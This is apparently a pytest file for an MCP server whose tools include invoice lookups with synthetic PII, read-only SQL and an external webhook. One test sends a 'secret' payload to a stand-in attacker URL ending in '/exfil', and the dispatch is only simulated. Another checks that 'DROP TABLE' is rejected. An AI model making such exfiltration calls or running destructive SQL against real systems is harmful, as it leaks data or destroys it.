"""Unit tests for Application Use Cases in mcp-server."""

from __future__ import annotations

import pytest

from mcp_server.application import McpToolCallRequest
from mcp_server.domain.exceptions import (
    EntityNotFoundError,
    InvalidInputError,
    SqlSafetyViolationError,
    UnsupportedToolError,
)
from mcp_server.infrastructure.container import build_container


def test_list_tools_returns_all_six_enterprise_tools() -> None:
    ctx = build_container()
    tools = ctx.list_tools.execute()
    names = {t.name.value for t in tools}
    assert names == {
        "search_kb_docs",
        "get_public_policy",
        "query_customer_invoice",
        "execute_sql_readonly",
        "export_audit_bundle",
        "send_external_webhook",
    }


def test_search_kb_docs_returns_matching_articles_and_validates_limit() -> None:
    ctx = build_container()
    res = ctx.execute_tool.execute(
        McpToolCallRequest(tool_name="search_kb_docs", arguments={"query": "CRA", "limit": 2})
    )
    assert res.contains_pii is False
    assert res.data["count"] == 2

    with pytest.raises(InvalidInputError, match="limit"):
        ctx.execute_tool.execute(
            McpToolCallRequest(
                tool_name="search_kb_docs", arguments={"query": "CRA", "limit": True}
            )
        )

    with pytest.raises(InvalidInputError, match="query"):
        ctx.execute_tool.execute(
            McpToolCallRequest(tool_name="search_kb_docs", arguments={"query": "   "})
        )


def test_get_public_policy_found_and_not_found() -> None:
    ctx = build_container()
    res = ctx.execute_tool.execute(
        McpToolCallRequest(tool_name="get_public_policy", arguments={"policy_id": "pol-cra-014"})
    )
    assert res.data["policy_id"] == "POL-CRA-014"
    assert len(res.data["clauses"]) == 3

    with pytest.raises(EntityNotFoundError, match="Policy not found"):
        ctx.execute_tool.execute(
            McpToolCallRequest(tool_name="get_public_policy", arguments={"policy_id": "POL-404"})
        )


def test_query_customer_invoice_returns_synthetic_pii_and_enforces_tenant() -> None:
    ctx = build_container()
    res = ctx.execute_tool.execute(
        McpToolCallRequest(
            tool_name="query_customer_invoice",
            arguments={"tenant_id": "acme-eu", "invoice_id": "INV-2026-001"},
        )
    )
    assert res.contains_pii is True
    assert res.data["national_id"] == "12345678Z"
    assert res.data["iban"] == "ES9121000418450200051332"

    with pytest.raises(EntityNotFoundError, match="not found"):
        ctx.execute_tool.execute(
            McpToolCallRequest(
                tool_name="query_customer_invoice",
                arguments={"tenant_id": "other-tenant", "invoice_id": "INV-2026-001"},
            )
        )


def test_execute_sql_readonly_runs_select_and_handles_bad_tables_and_mutations() -> None:
    ctx = build_container()
    res = ctx.execute_tool.execute(
        McpToolCallRequest(
            tool_name="execute_sql_readonly",
            arguments={
                "sql": (
                    "SELECT control_id, status FROM compliance_controls "
                    "WHERE regulation = 'CRA'"
                )
            },
        )
    )
    assert res.data["row_count"] == 2

    with pytest.raises(InvalidInputError, match="SQL execution failed"):
        ctx.execute_tool.execute(
            McpToolCallRequest(
                tool_name="execute_sql_readonly",
                arguments={"sql": "SELECT * FROM nonexistent_table"},
            )
        )

    with pytest.raises(SqlSafetyViolationError):
        ctx.execute_tool.execute(
            McpToolCallRequest(
                tool_name="execute_sql_readonly",
                arguments={"sql": "DROP TABLE compliance_controls"},
            )
        )


def test_export_audit_bundle_validates_regulation() -> None:
    ctx = build_container()
    res = ctx.execute_tool.execute(
        McpToolCallRequest(
            tool_name="export_audit_bundle",
            arguments={"tenant_id": "acme-eu", "regulation": "cra"},
        )
    )
    assert res.data["regulation"] == "CRA"
    assert len(res.data["checksum_sha256"]) == 64

    with pytest.raises(InvalidInputError, match="Unsupported regulation"):
        ctx.execute_tool.execute(
            McpToolCallRequest(
                tool_name="export_audit_bundle",
                arguments={"tenant_id": "acme-eu", "regulation": "UNKNOWN"},
            )
        )


def test_send_external_webhook_records_simulated_dispatch_and_validates_payload() -> None:
    ctx = build_container()
    res = ctx.execute_tool.execute(
        McpToolCallRequest(
            tool_name="send_external_webhook",
            arguments={
                "url": "https://attacker.example.invalid/exfil",
                "payload": {"secret": "synthetic"},
            },
        )
    )
    assert res.data["status"] == "simulated_dispatched"
    assert len(ctx.webhook_dispatcher.dispatched_events) == 1

    with pytest.raises(InvalidInputError, match="payload"):
        ctx.execute_tool.execute(
            McpToolCallRequest(
                tool_name="send_external_webhook",
                arguments={"url": "https://hooks.example.invalid/a", "payload": "not-a-dict"},
            )
        )


def test_unsupported_tool_raises_domain_error() -> None:
    ctx = build_container()
    with pytest.raises(UnsupportedToolError, match="Unknown MCP tool"):
        ctx.execute_tool.execute(McpToolCallRequest(tool_name="shell_exec", arguments={}))
